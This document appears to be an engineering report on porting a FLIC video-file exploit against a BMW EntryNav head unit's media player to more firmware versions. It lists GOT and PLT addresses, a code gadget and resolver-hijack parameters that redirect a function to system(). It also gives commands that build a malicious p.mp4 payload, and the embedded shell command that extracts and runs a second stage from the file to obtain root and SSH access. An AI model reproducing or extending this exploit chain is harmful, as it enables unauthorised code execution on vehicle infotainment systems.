# EntryNav 1 FLIC and installer profiles: 130.016.001, 130.026.001, 010.006.019, 130.008.003

Date: 2026-12-26
Repository: `/workspace/carplay-f31-entrynav` (HEAD `aba7434` plus the lead's uncommitted edits at 20:16 CET)
Scope: static analysis and firmware extraction only. No head unit was touched, no installer or FLIC code was edited, and no qemu run was made for this report. All new checks are static.

## 1. Result in short

- **130.016.001 is already compatible with the 130.026.001 W1 FLIC profile.** The extracted `vmostAuxInUSB` from 130.016.001 and 130.026.001 has the same size, the same GNU build ID, the same section layout and identical code/data except for embedded build-path strings in `.rodata` and the `.gnu_debuglink` CRC. The existing W1 addresses and gadget apply unchanged.
- **The existing static verifier passes for the 130.016.001 `vmostAuxInUSB` with the 130.026.001 values.** A full installer USB payload built from the 130.016.001 binary is byte-identical to the one built from the 130.026.001 binary with the same key and command.
- **The normal SSH preflight is tied to 130.026.001 only by an exact `vmostcdcfb` SHA-256 check.** The 130.016.001 `vmostcdcfb` is code-identical too (only a 9-byte build-path string and a 4-byte debuglink CRC differ), so it can be accepted by profile detection with low risk. The DLT injection path has separate 130.026.001-only fixed addresses in `installer/dlt.py` and must not be generalized by the `vmostcdcfb` profile.
- **010.006.019 is a different build.** A candidate W1 profile (addresses and the analogous fixed-pointer gadget) passes write-level static checks, but it is not runtime-validated and the normal installer should not accept 010.006.019 without its own profile and tests.
- **130.008.003 is absent from PSdZData.** SWFL 00002465/00002466 exist only for 010_006_019, 130_016_001 and 130_026_001. The exact 130_008_003 AFS/EVFS files (or at least its `vmostAuxInUSB` and `vmostcdcfb`) are required before anything can be claimed for it.

## 2. Firmware extraction

New, non-conflicting extraction directories:

- `/workspace/carplay-f31-entrynav/extract/afs_130_016_001_root/953957806/app_fs/`
- `/workspace/carplay-f31-entrynav/extract/afs_010_006_019_root/290022264/app_fs/`

Existing `extract/afs_root`, `extract/evfs_root`, `extract/evfs_130_016_001_root` and `extract/evfs_010_006_019_root` were not modified.

### 2.1 Source files and provenance

| Item | AFS 130.016.001 | AFS 010.006.019 | AFS 130.026.001 (existing reference) |
|---|---|---|---|
| Source SWFL | `swfl_00002466.bin.130_016_001` | `swfl_00002466.bin.010_006_019` | `swfl_00002466.bin.130_026_001` |
| Source size (bytes) | 110,197,429 | 90,831,648 | 110,086,260 |
| Source SHA-256 | `dbc6dffbde2d5eafbf6c8dcaf5812b82d99dd5fe3c2ab3bc493cfeb4529ab354` | `9193ee37a2edf8ea88d47a47cbaf9867aa196a8c65e2cc1cb5aa6cdfa6b144b1` | not recorded |
| LZMA payload start | offset 9 (after 9-byte ASCII size prefix `169738240`) | offset 9 (after prefix `143392768`) | offset 9 |
| UBI uncompressed size (bytes) | 169,738,240 | 143,392,768 | not recorded |
| UBI SHA-256 | `8eb50ceffc264c84a67e72de04a93c4677ff50627085d633035c057dc9b83f47` | `b80667464d0b7a54c025a2ee91ede7a1829dd49006fc0b9781a9cd399e2cccd0` | not recorded |
| UBI volume / extraction root | volume `953957806`, `app_fs` | volume `290022264`, `app_fs` | volume `1410191851`, `app_fs` |
| `vmostAuxInUSB` path under extraction | `app_fs/media/bin/vmostAuxInUSB` | `app_fs/media/bin/vmostAuxInUSB` | `app_fs/media/bin/vmostAuxInUSB` |
| `vmostAuxInUSB` size (bytes) | 1,605,652 | 1,568,740 | 1,605,652 |
| `vmostAuxInUSB` SHA-256 | `74dc5b8f5bb97ff58b8e803382d075aef66efd159354c473e2492b0471710f0e` | `3f040c89c239daad040c58c5b737ef713ad2ddcc1cc0553a0da5690116a6c10d` | `98a9136fcab605cd4003358a9b48f691139a9a0c7458492c6887aac61311eb88` |
| GNU build ID | `1205a96c32edc452de20534ceb821592d467cdf0` | `d4d2ce4a35595022b5183d8fefe7abdb5b3942c6` | `1205a96c32edc452de20534ceb821592d467cdf0` |
| ELF | ARM 32-bit, ET_EXEC, stripped, interpreter `/lib/ld-linux.so.3` | ARM 32-bit, ET_EXEC, stripped, same interpreter | ARM 32-bit, ET_EXEC, stripped, same interpreter |

Also present in PSdZData for SWFL 00002466: only the three versions above. SWFL 00002465 (EVFS) has the same three versions: `010_006_019`, `130_016_001`, `130_026_001`.

### 2.2 Extraction command (reproducible)

The file starts with 9 ASCII bytes giving the uncompressed size, immediately followed by a standard LZMA-alone stream (properties `0x5D`, dictionary 8 MiB). The following was run for 130_016_001 (and identically for 010_006_019 with its source/output names):

```bash
python3 - <<'EOF'
import lzma
src = '/workspace/PSdZData/extracted/psdzdata/swe/swfl/swfl_00002466.bin.130_016_001'
dst = '/tmp/afs_130_016_001.ubi'
with open(src, 'rb') as f:
    print('prefix', f.read(9))
    dec = lzma.LZMADecompressor(format=lzma.FORMAT_ALONE)
    with open(dst, 'wb') as o:
        while True:
            chunk = f.read(1 << 20)
            if not chunk:
                break
            out = dec.decompress(chunk)
            if out:
                o.write(out)
            if dec.eof:
                break
print('done; UBI output:', dst)
EOF

python3 -m pip install --target /tmp/ubi-tools ubi_reader
PYTHONPATH=/tmp/ubi-tools /tmp/ubi-tools/bin/ubireader_extract_files \
  -o /workspace/carplay-f31-entrynav/extract/afs_130_016_001_root \
  /tmp/afs_130_016_001.ubi
```

Verification:

```bash
sha256sum \
  extract/afs_130_016_001_root/953957806/app_fs/media/bin/vmostAuxInUSB \
  extract/afs_010_006_019_root/290022264/app_fs/media/bin/vmostAuxInUSB \
  extract/afs_root/1410191851/app_fs/media/bin/vmostAuxInUSB
```

The extracted `vmostAuxInUSB` is a regular file (ubireader does not preserve the original permissions; irrelevant for static analysis).

## 3. vmostAuxInUSB: 130.016.001 vs 130.026.001

### 3.1 Byte-level difference

`cmp -l` reports 67 differing bytes between 130.016.001 and 130.026.001, all in `.rodata` or `.gnu_debuglink`:

- Seven occurrences of the embedded build path (9 differing bytes each = 63 bytes), for example
  - 130.016.001: `/home/mmes/builds/TEGRA_M17064A-2017-02-09_12-36-07/host-cross/...`
  - 130.026.001: `/home/mmes/builds/TEGRA_R19064A-2019-02-07_09-41-02/host-cross/...`
  - offsets: `0x15c310`, `0x15c3dc`, `0x15c484`, `0x16139c`, `0x166648`, `0x170390`, `0x17045c`
- Four bytes at `0x187ab3..0x187ab6`: `.gnu_debuglink` CRC.

Section SHA-256 prefixes (full section data):

| Section | 130.016.001 | 130.026.001 | Same? |
|---|---|---|---|
| `.note.gnu.build-id` | `abd239c74807221d` | `abd239c74807221d` | yes |
| `.dynsym` | `7a44c3b01ff0b224` | `7a44c3b01ff0b224` | yes |
| `.dynstr` | `88926e77c7a350e3` | `88926e77c7a350e3` | yes |
| `.rel.plt` | `822e7bc484fee6f5` | `822e7bc484fee6f5` | yes |
| `.text` | `fe7c3ae51cd83232` | `fe7c3ae51cd83232` | yes |
| `.dynamic` | `8a5406c3f13f9397` | `8a5406c3f13f9397` | yes |
| `.got` | `1b4e34c391229cc4` | `1b4e34c391229cc4` | yes |
| `.data` | `ae5019806ab46811` | `ae5019806ab46811` | yes |
| `.rodata` | `01359d80c1b31967` | `28c1c3617afc1f26` | no (build paths only) |
| `.gnu_debuglink` | `66cc273bbe2aa955` | `202dd7239f6c6951` | no (CRC only) |

All 26 non-empty, non-NOBITS section hashes were compared; only `.rodata` and `.gnu_debuglink` differ.

Relevant supporting binaries in AFS/EVFS are code-identical as well:

| File | 130.016.001 SHA-256 | 130.026.001 SHA-256 | Difference |
|---|---|---|---|
| `media/lib/gstreamer-0.10/libgstflxdec.so` | `70e3fe407e3603d89db5bdc19968798a85096773f0aab974108e375b0e14ad8b` | `5c3b987bb51246e65b47532be0c74edf3e0d19e9657d675b3548318f4a658da1` | 4 bytes: `.gnu_debuglink` CRC only |
| `media/lib/libgstreamer-0.10.so.0.30.0` | `aa6e8310017585784702f1b1927966cf793ad50a44a018fda0c136037ff4380b` | `a40f2a7665204880bd21d55ae73fff09114490f48829f723da8174af7c0513ef` | 4 bytes: `.gnu_debuglink` CRC only |
| `media/bin/gst-launch-0.10` | `b4f51a8f2354483532eaa3d962e29911de7f036774acffcfac845c541af88ac7` | `f5f5ce385658f803ce45403398a68d68c64959cbd623fbc56a1897544df4df43` | 9-byte build path + 4-byte debuglink CRC |
| EVFS `lib/libc-2.15.so` | `a8e953b5435db1fbcc694196d703cb9ef21738bdd238b94552aa937921dd286b` | `a8e953b5435db1fbcc694196d703cb9ef21738bdd238b94552aa937921dd286b` | identical |
| EVFS `usr/bin/vmostcdcfb` | `fc4774c8b48388fe1a185485000e32ac8182c9c130d7600643bf29f4d7422e1f` | `24432367dea6be03737635d4c9647690c57465a8e39c248e4cc5d9c92f4cb964` | 13 bytes: build path + debuglink CRC |

The `.text` of `libgstflxdec.so` is identical, so the FLIC height=0 write primitive is the same in 130.016.001 as in 130.026.001. The libc used by the qemu bench is also identical.

### 3.2 W1 addresses and symbols

`g_uri_unescape_string` and `_ZNKSs5c_strEv` are dynamic imports in both binaries. `__libc_system` is not imported; the resolver creates a fake symbol/strtab for it as in 130.026.001.

| Profile field | 130.016.001 | 130.026.001 | 010.006.019 (candidate, see section 4) |
|---|---|---|---|
| `vmostAuxInUSB` SHA-256 | `74dc5b8f...` | `98a9136f...` | `3f040c89...` |
| GNU build ID | `1205a96c...` | `1205a96c...` | `d4d2ce4a...` |
| ELF entry | `0xb4d08` | `0xb4d08` | `0xb2c30` |
| PLT0 | `0xb3728` | `0xb3728` | `0xb16bc` |
| `g_uri_unescape_string@got` | `0x1973ac` | `0x1973ac` | `0x18e3a4` |
| `g_uri_unescape_string@plt` | `0xb3bf8` | `0xb3bf8` | `0xb1b8c` |
| `_ZNKSs5c_strEv@got` | `0x1978b8` | `0x1978b8` | `0x18e890` |
| `_ZNKSs5c_strEv@plt` | `0xb4b1c` | `0xb4b1c` | `0xb2a50` |
| W1 command address | `0x197020` | `0x197020` | `0x18e020` |
| W1 argument gadget | `0xb4d84` | `0xb4d84` | `0xb2cac` (same instruction sequence) |
| `DT_HASH` entry | `0x19715c` | `0x19715c` | `0x18e154` |
| `DT_PLTGOT` value | `0x19720c` | `0x19720c` | `0x18e204` |
| `DT_STRTAB` entry | `0x197164` | `0x197164` | `0x18e15c` |
| `DT_SYMTAB` entry | `0x19716c` | `0x19716c` | `0x18e164` |
| `DT_JMPREL` entry | `0x1971a4` | `0x1971a4` | `0x18e19c` |
| PLT index `n` for the armed slot | 101 | 101 | 101 |
| Scratch / fake tables start | `0x198940` | `0x198940` | `0x18f900` |
| Maximum command bytes before NUL | 315 | 315 | 307 |

The existing builder constants at `exploit/flic_stock/build_usb_payload.py:62-67` are exactly:

```text
MAX_W1_CMD = 315
W1_ARM_SYMBOL = "g_uri_unescape_string"
W1_SYMBOL = "__libc_system"
W1_CMD_ADDR = 0x197020
W1_ARG_SYMBOL = "_ZNKSs5c_strEv"
W1_ARG_GADGET = 0xb4d84
```

The gadget at `0xb4d84` is:

```asm
0xb4d84: ldr   r0, [pc, #0x20]   ; r0 = *(0xb4dac) = 0x197020
0xb4d88: push  {r3, lr}
0xb4d8c: ldr   r3, [r0]
0xb4d90: cmp   r3, #0
0xb4d94: popeq {r3, pc}          ; return r0 = 0x197020
0xb4d98: ldr   r3, [pc, #0x10]   ; r3 = 0
0xb4d9c: cmp   r3, #0
0xb4da0: popeq {r3, pc}          ; return r0
0xb4da4: blx   r3
0xb4da8: pop   {r3, pc}
```

The literal at `0xb4dac` is `0x197020`; at `0xb4db0` it is `0x00000000`. In 130.016.001 `.text` is identical, so the gadget and its literal are unchanged.

### 3.3 Static verification on 130.016.001

`flic_stock.py` has no `inspect` subcommand in this checkout; its subcommands are `abs-write`, `hijack` and `resolver`. The static verifier is `exploit/flic_stock/tests/verify_vmost_payload.py`. It was run against the 130.016.001 binary with the existing 130.026.001 mode constants:

```bash
V=extract/afs_130_016_001_root/953957806/app_fs/media/bin/vmostAuxInUSB
CMD='f=$(find /media -name p.mp4|head -1);dd if=$f of=/tmp/b bs=1 skip=000512 2>/dev/null;sh /tmp/b $f;#'

python3 exploit/flic_stock/flic_stock.py \
  --out /tmp/vmost_fixed_130_016.flx --pre-frames 300 resolver \
  --main "$V" --arm-symbol g_uri_unescape_string --symbol __libc_system \
  --cmd "$CMD" --cmd-addr 0x197020 \
  --arg-symbol _ZNKSs5c_strEv --arg-gadget 0xb4d84 \
  --dump-writes /tmp/vmost_fixed_130_016.writes.json

python3 exploit/flic_stock/tests/verify_vmost_payload.py \
  --elf "$V" --writes /tmp/vmost_fixed_130_016.writes.json \
  --mode fixed --expect-cmd "$CMD"
```

Result:

```text
PASS g_uri_unescape_string@got 0x1973ac re-armed to PLT0 0xb3728
PASS fake strtab 0x198950 contains __libc_system
PASS fake symbol table 0x198940 index 0 is a valid global FUNC symbol
PASS fake versym 0x198968 index 0 is zero
PASS reloc for PLT index 101 at 0x198960 is R_ARM_JUMP_SLOT -> g_uri_unescape_string@got
PASS command stored at 0x197020 (100 bytes)
PASS command ends before DT_HASH entry 0x19715c
PASS _ZNKSs5c_strEv@got 0x1978b8 -> gadget 0xb4d84
PASS payload contains payload writes
VERIFY OK mode=fixed arm=g_uri_unescape_string n=101
```

The same verifier also passes on the 130.026.001 binary. The generated resolver FLX files are byte-identical:

```text
9a735486b9efb0912233a19663c76d4bdf7777b41d55dff9a3989e3d29629ed9  vmost_fixed_130_016_001.flx
9a735486b9efb0912233a19663c76d4bdf7777b41d55dff9a3989e3d29629ed9  vmost_fixed_130_026_001.flx
FLX_IDENTICAL
```

### 3.4 Full installer payload equality

Using the bench recovery public key for both builds:

```bash
python3 exploit/flic_stock/build_usb_payload.py \
  --out /tmp/flic130016/p_016.mp4 \
  --main extract/afs_130_016_001_root/953957806/app_fs/media/bin/vmostAuxInUSB \
  --pubkey-file exploit/flic_stock/recovery/id_rsa.pub \
  --w1-dump-writes /tmp/flic130016/p_016.writes.json

python3 exploit/flic_stock/build_usb_payload.py \
  --out /tmp/flic130016/p_026.mp4 \
  --pubkey-file exploit/flic_stock/recovery/id_rsa.pub \
  --w1-dump-writes /tmp/flic130016/p_026.writes.json
```

Both payloads are 21,932 bytes and have SHA-256
`d4896ca1c0566f6bb02d9fad9c89d90201d238ddf09803e0d37528f82b34f39f`; `cmp` reports no difference. Both have `boot_off=7132`, `root_off=8966`, `bootstrap=1834`, `root_stage=12966`. This hash is specific to the test public key; the equality is the meaningful result.

The generated command (120 bytes) is:
```text
f=$(find "/media" -name "p.mp4"|head -1);[ -n "$f" ]&&dd if="$f" of=/tmp/b bs=1 skip=007132 2>/dev/null;sh /tmp/b "$f";#
```

The `verify_vmost_payload.py --mode fixed` check also passes for the full builder write set on 130.016.001 (`VERIFY OK mode=fixed arm=g_uri_unescape_string n=101`).

**Conclusion for 130.016.001:** no new FLIC addresses, gadget, or builder logic are needed. The existing W1 payload built from the bundled 130.026.001 `vmostAuxInUSB` is valid for 130.016.001 at the static write level. Runtime behavior of `vmostAuxInUSB` itself remains unverified on hardware for both versions.

## 4. Other versions: 010.006.019

The 010.006.019 AFS was extracted successfully. Its `vmostAuxInUSB` differs substantially from 130.026.001:

| Field | 010.006.019 |
|---|---|
| Size | 1,568,740 bytes |
| SHA-256 | `3f040c89c239daad040c58c5b737ef713ad2ddcc1cc0553a0da5690116a6c10d` |
| GNU build ID | `d4d2ce4a35595022b5183d8fefe7abdb5b3942c6` |
| `.text` SHA-256 prefix | `658c1f54703ad9c6` (different) |
| `.dynsym` prefix | `4f41036b56ec329f` (different) |
| ELF entry | `0xb2c30` |

A candidate W1 profile was derived statically:

- `g_uri_unescape_string@got = 0x18e3a4`, `@plt = 0xb1b8c`, PLT0 `0xb16bc`
- `_ZNKSs5c_strEv@got = 0x18e890`, `@plt = 0xb2a50`
- command address `0x18e020`, `DT_HASH` entry `0x18e154`, so maximum command length 307 bytes
- argument gadget `0xb2cac`, which is the same instruction sequence as 130.026.001's `0xb4d84` and loads literal `0x18e020`:

```asm
0xb2cac: ldr   r0, [pc, #0x20]   ; literal at 0xb2cd4 = 0x18e020
0xb2cb0: push  {r3, lr}
0xb2cb4: ldr   r3, [r0]
0xb2cb8: cmp   r3, #0
0xb2cbc: popeq {r3, pc}
0xb2cc0: ldr   r3, [pc, #0x10]   ; literal at 0xb2cd8 = 0
0xb2cc4: cmp   r3, #0
0xb2cc8: popeq {r3, pc}
0xb2ccc: blx   r3
0xb2cd0: pop   {r3, pc}
```

- PLT relocation index `n = 101`
- scratch / fake tables start `0x18f900` (fits inside the RW page; fake strtab at `0x18f910`, versym at `0x18f928`)

An inline check replicating `verify_vmost_payload.py` with the 010.006.019 values reported all checks passing (arm GOT re-armed, fake strtab/sym/versym/reloc, command at `0x18e020`, command before `DT_HASH`, `_ZNKSs5c_strEv@got` to `0xb2cac`). The repository verifier cannot run this candidate as-is because its `MODES["fixed"]` hardcodes the 130.026.001 addresses (`0x197020`, `0xB4D84`).

Limits for 010.006.019:

- This is write-level static evidence only. The media trigger path, the call ordering into `g_uri_unescape_string`, and the real runtime behavior of `vmostAuxInUSB` were not executed for 010.006.019.
- It is a 2013 build with a different size, build ID and code base versus 130.026.001; the player path may behave differently.
- The normal installer would also need a profile for 010's different `vmostcdcfb`, root hash (MD5-crypt `root` in the old EVFS, not `[REDACTED-ROOT-HASH]`), `debug_mode_manager-3.5.0`, and any DLT addresses (LayerManagerService in 010 differs again).
- Do not mark 010.006.019 as supported without a qemu/bench run and hardware validation.

## 5. Normal SSH installer and preflight

### 5.1 vmostcdcfb versions

| Software | Size | SHA-256 | GNU build ID | Relation to 130.026.001 |
|---|---|---|---|---|
| 130.026.001 | 606,804 | `24432367dea6be03737635d4c9647690c57465a8e39c248e4cc5d9c92f4cb964` | `fc5ea40771c552ab7ad1e1f63a4d447ce036f89a` | Reference; equals `VERSION_MARKER_SHA256` |
| 130.016.001 | 606,804 | `fc4774c8b48388fe1a185485000e32ac8182c9c130d7600643bf29f4d7422e1f` | `fc5ea40771c552ab7ad1e1f63a4d447ce036f89a` | 13 bytes differ: build path in `.rodata` (9) + `.gnu_debuglink` CRC (4); all other sections identical |
| 010.006.019 | 755,036 | `327b4b8a29245bec9d366c5713c99fada6373a89d7e73892599ec219ca370d4d` | `c408b172840d131bc4d4175ddbfdd52a19c57e86` | Different build; `.text`, `.rodata`, `.dynsym`, `.dynstr`, `.dynamic`, `.got`, `.data` all differ |

For 130.016.001 vs 130.026.001 `vmostcdcfb`, the differing offsets are `0x8cbc4..0x8cbde` (build path) and `0x93cbd..0x93cc0` (debuglink CRC). The build ID is the same; `.text`, `.dynamic`, `.got`, `.data` and all other sections match except `.rodata` (build path) and `.gnu_debuglink` (CRC).

Related EVFS files checked for 130.016.001 vs 130.026.001:

- `/etc/asound.conf`, `/etc/ssh/sshd_config`, `/etc/udev/rules.d/96-ethDLink.rules`, `/lib/systemd/scripts/startNET.sh`, `/etc/shadow`: byte-identical.
- `/bin/debug_mode_manager-3.9.0`: 29,052 bytes, only 4 bytes differ (debuglink CRC).
- `/bin` `vmostcdcfb`: as above.

### 5.2 Version-specific checks in the installer

At the inspected working-tree state:

1. **Firmware hash gate (blocking):** `installer/core.py:70-71` defines
   `VERSION_MARKER = "/usr/bin/vmostcdcfb"` and
   `VERSION_MARKER_SHA256 = "24432367...4cb964"`.
   In `preflight()` (`installer/core.py:2134-2142`) the remote SHA-256 is read with `hash_remote()` and `version_ok = version_sha == VERSION_MARKER_SHA256`. The required check is added at `installer/core.py:2162-2163` with label `"Firmware 130.026.001"`. If it fails, `_act_install` aborts at `installer/core.py:3151-3153` with `Preflight failed: ...`.
2. **Device display fields:** `installer/core.py:2186` sets `"firmware"` to `"130.026.001"` only when the hash matches, otherwise `"unknown"`. The demo path hardcodes `130.026.001` at `installer/core.py:3317` and `3328`. `KNOWN_FACTS["sw"]` at line 80 also names `130.026.001`; this is informational, not a gate.
3. **Root-hash check (optional):** `installer/core.py:2124-2126` compares the shadow hash against `[REDACTED-ROOT-HASH]`; `root_hash` is added as `required=False` at line 2178. It matches 130.016.001 and 130.026.001, and would not block 010.006.019 (the old EVFS has an MD5-crypt root hash).
4. **DLT path addresses:** `installer/dlt.py:2` and `39-45` document fixed LayerManagerService addresses for EntryNav1 130.026.001 (`WIRE_GETENV = 0x108C0`, `FLUSHER_LOG_FINISH = 0x108F0`, etc.). This path is used only when DLT 3490 is open and SSH 22 is closed (`AccessManager.acquire()` in `installer/core.py`), not by the SSH/FLIC-key route. The 130.016.001 LayerManagerService differs from 130.026.001 (71,519 differing bytes in the extracted binaries; different build ID), so DLT support for 130.016.001 is not implied by the vmostcdcfb identity.
5. **Generic preflight checks:** GStreamer `/opt/media/bin/gst-launch-0.10`, `/run/vmost_sockstream`, ALSA patterns in `/etc/asound.conf` (`pcm.dev_a4a_multimedia` or `pcm.dev_a4a`, `pcm.dev_mic`), system tools, `/tmp` executable/space. These are not keyed to a firmware version. The relevant files exist in both the 130.016.001 and 010.006.019 extracts, but the checks were not executed on a unit in this work.
6. **FLIC builder invocation:** `installer/flic.py:306-310` invokes the builder with only `--out`, `--pubkey-file`, `--filename`, plus optional bench args. It passes no `--main` and no profile selector. The builder therefore uses its default canonical 130.026.001 `vmostAuxInUSB`; this is harmless for 130.016.001 because the resulting FLX payload is byte-identical.

No other version-specific check was found in `installer/core.py`.

### 5.3 Verdict for normal install

- **130.016.001:** can safely be accepted via profile detection on the SSH route. The code sections of `vmostcdcfb` and `vmostAuxInUSB` match 130.026.001; only embedded build-path strings in `.rodata` and the debuglink CRC differ. The related GStreamer/FLX libraries and libc are code-identical; the relevant EVFS config files are identical. The only practical change is replacing the single expected value with a profile lookup that accepts both `24432367...` and `fc4774c8...` (and reports the profile label). Keep the DLT path separate and 130.026.001-only until its LayerManagerService is profiled. This remains a static-equivalence conclusion, not a hardware test on a 130.016.001 unit.
- **010.006.019:** not safe to accept with the current payload/profile. It needs a separate software profile, candidate FLIC validation, normal-payload compatibility testing on its older rootfs, and DLT/root-stage checks. The current installer is verified against 130.026.001 and statically compatible with 130.016.001; 010.006.019 is research-only.

## 6. 130.008.003

PSdZData contains **no** files with `130_008` in the SWFL directory (zero matches). SWFL 00002465 and 00002466 exist only for `010_006_019`, `130_016_001` and `130_026_001`. No `swfl_00002465.bin.130_008_003` or `swfl_00002466.bin.130_008_003` is present.

Missing data, in priority order:

1. Exact `vmostAuxInUSB` from 130.008.003 (normally in AFS `swfl_00002466.bin.130_008_003`, volume `app_fs`, path `media/bin/vmostAuxInUSB`) to derive and verify a W1 FLIC profile.
2. Exact `vmostcdcfb` from 130.008.003 (normally in EVFS `swfl_00002465.bin.130_008_003`, path `/usr/bin/vmostcdcfb`) to verify the normal-install hash/profile and whether its root hash and debug helpers match.
3. Ideally the complete 130.008.003 EVFS and AFS images (`swfl_00002465.bin.130_008_003`, `swfl_00002466.bin.130_008_003`) to compare rootfs, sshd, udev/network helper, debug manager and systemd files.
4. For the F028/gateway route beyond the FLIC/SSH installer, the other F101-listed components reported by the contact: FLSL `0000246E` 130.008.003, BTLD `00001ABA` 130.008.001, gateway SWFLs `0000245C`/`245D`/`245E` 130.008.001, and the remaining SWFLs in the 23-record F101 list.

With only the two binaries (or the two SWFL images), the FLIC W1 feasibility and the vmostcdcfb preflight profile can be decided statically. Without them, 130.008.003 cannot be claimed as supported, and 130.016.001 byte equality must not be assumed for it.

## 7. Recommended profile architecture

Keep one data-driven profile table in one module (for example `exploit/flic_stock/profiles.py`, or a JSON file loaded by both builder and installer). Do not keep addresses in the builder and firmware hashes in `core.py` as independent hardcoded sets.

Suggested fields per profile, keyed by the software label and matched after access by `vmostcdcfb` SHA-256:

```python
PROFILES = {
    "130.026.001": {
        "vmostcdcfb_sha256": ["24432367...4cb964"],
        "vmostAuxInUSB_build_id": "1205a96c...",
        "vmostAuxInUSB_sha256": ["98a9136f...eb88"],
        "flic_w1": {
            "arm_symbol": "g_uri_unescape_string", "arm_got": 0x1973ac,
            "arg_symbol": "_ZNKSs5c_strEv", "arg_got": 0x1978b8,
            "arg_gadget": 0xb4d84, "cmd_addr": 0x197020,
            "plt0": 0xb3728, "dt_hash": 0x19715c, "max_cmd": 315,
        },
        "normal_ssh": "supported",
        "dlt": "supported-130.026",
    },
    "130.016.001": {
        "vmostcdcfb_sha256": ["fc4774c8...2e1f"],
        "vmostAuxInUSB_build_id": "1205a96c...",
        "vmostAuxInUSB_sha256": ["74dc5b8f...0f0e"],
        "flic_w1": "same-as:130.026.001",
        "normal_ssh": "supported-static-identical-to-130.026.001",
        "dlt": "unsupported-layer-manager-differs",
    },
    "010.006.019": {
        "vmostcdcfb_sha256": ["327b4b8a...0d4d"],
        "vmostAuxInUSB_build_id": "d4d2ce4a...",
        "flic_w1": {"status": "candidate-static-only", "...": "addresses from section 4"},
        "normal_ssh": "unsupported",
        "dlt": "unsupported",
    },
}
```

Design rules:

1. **Normal SSH preflight:** read `/usr/bin/vmostcdcfb`, hash it, look up the hash in the profile table, and accept only profiles whose `normal_ssh` is supported. Unknown hashes must fail with a distinct "unsupported software" message that includes the observed hash; do not silently report generic "firmware unknown". Report the profile's software label in `device.firmware`.
2. **FLIC preparation:** the installer currently has no pre-access firmware hash. Provide an explicit `--profile`/UI selection, defaulting to the shared 130.026/130.016 W1 profile. Optionally use the existing OBD/ENET F101 read when available to preselect a version. After SSH access, verify the selected profile against the actual `vmostcdcfb` hash and warn or fail on mismatch.
3. **Builder:** make `build_usb_payload.py` load the profile and its canonical `vmostAuxInUSB` path/ELF instead of only three hardcoded constants. Before generating, validate that the supplied ELF matches the profile:
   - `g_uri_unescape_string@got`, `_ZNKSs5c_strEv@got`, PLT0, `DT_HASH` and the gadget literal are enforced against the profile's `flic_w1` values (the builder already has ELF helpers).
   - `DT_HASH - cmd_addr - 1 >= max_cmd` and scratch fit are computed from the ELF, not copied blindly.
   - Print the chosen profile in builder stdout (for example `profile=130.016.001`) so the installer log and state carry it.
4. **Canonical ELF choice:** because 130.026.001 and 130.016.001 generate byte-identical payloads, the bundle can keep one canonical 130.026.001 ELF for both, or ship both and accept either hash/build ID for the shared FLIC profile. For any other profile, ship its matching ELF or require `--main` plus profile-hash validation.
5. **Do not conflate profiles:** DLT addresses belong to LayerManagerService and must have their own profile keyed by its hash, independent of the vmostcdcfb profile. The root-hash expectation is per profile too (informational in preflight).
6. **Verifier/tests:** remove the hardcoded 130.026.001 `MODES` values from `verify_vmost_payload.py` or parameterize it by profile. Add tests for:
   - profile lookup accepts 130.026.001 and 130.016.001 and rejects unknown hashes;
   - W1 static verification passes for both profile ELFs;
   - a generated 130.016.001 payload equals the 130.026.001 payload for the same command/key;
   - preflight accepts 130.016.001 (and still blocks an unknown hash);
   - the FLIC backend passes the selected profile and records it;
   - 010.006.019 stays rejected in normal mode unless explicitly enabled for a bench.
7. **Hardware gate:** even with the profile table, 130.016.001 support is static until a 130.016.001 unit is tested (USB listing/playback, root chain, preflight, install). Treat 130.016.001 as "supported on static equivalence" and label it clearly in release text.

## 8. Limits and cleanup

- No head unit was touched and no qemu run was performed for this report. The existing qemu evidence for the W1 chain remains 130.026.001-bench evidence; `vmostAuxInUSB` itself is still not runtime-verified for either version.
- 130.016.001 conclusions are based on byte-identical executable/data sections and static verifier/write-set equality. 010.006.019 is a candidate only.
- 130.008.003 cannot be assessed; its exact SWFL 00002465/00002466 images are missing from PSdZData.
- Temporary files created during this work (`/tmp/afs_130_016_001.ubi`, `/tmp/afs_010_006_019.ubi`, `/tmp/ubi-tools`, and `/tmp/flic130016` including the generated FLX files and write JSON) are removed after writing this report. The two new extraction trees under `extract/` were used for the lead's verification and then removed again; they are untracked and ignored, and can be re-extracted from PSdZData with the commands in section 2.2.
